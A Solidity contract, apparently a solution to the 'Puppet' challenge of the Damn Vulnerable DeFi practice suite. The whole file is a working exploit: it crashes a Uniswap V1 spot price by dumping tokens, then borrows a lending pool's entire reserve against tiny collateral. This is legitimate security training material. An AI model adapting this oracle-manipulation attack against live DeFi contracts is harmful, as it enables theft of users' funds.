// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IUniswapV1Exchange {
    function tokenToEthSwapInput(
        uint256 tokensSold,
        uint256 minEth,
        uint256 deadline
    ) external returns (uint256 ethBought);
}

interface IPuppetPool {
    function borrow(uint256 amount, address recipient) external payable;
}

/// Damn Vulnerable DeFi — Puppet. The pool reads the token's price from the
/// exchange, and the exchange's price moves whenever it is traded with.
contract PuppetExploit {
    function attack(
        address token,
        address exchange,
        address pool,
        address recovery,
        uint256 tokens
    ) external payable {
        IERC20(token).approve(exchange, type(uint256).max);

        // Sell every token: the exchange keeps few ETH against many tokens.
        IUniswapV1Exchange(exchange).tokenToEthSwapInput(tokens, 1, block.timestamp + 1);

        // Now the pool asks little collateral for the whole reserve.
        IPuppetPool(pool).borrow{value: address(this).balance}(
            IERC20(token).balanceOf(pool),
            address(this)
        );

        IERC20(token).transfer(recovery, IERC20(token).balanceOf(address(this)));
        payable(msg.sender).transfer(address(this).balance);
    }

    receive() external payable {}
}
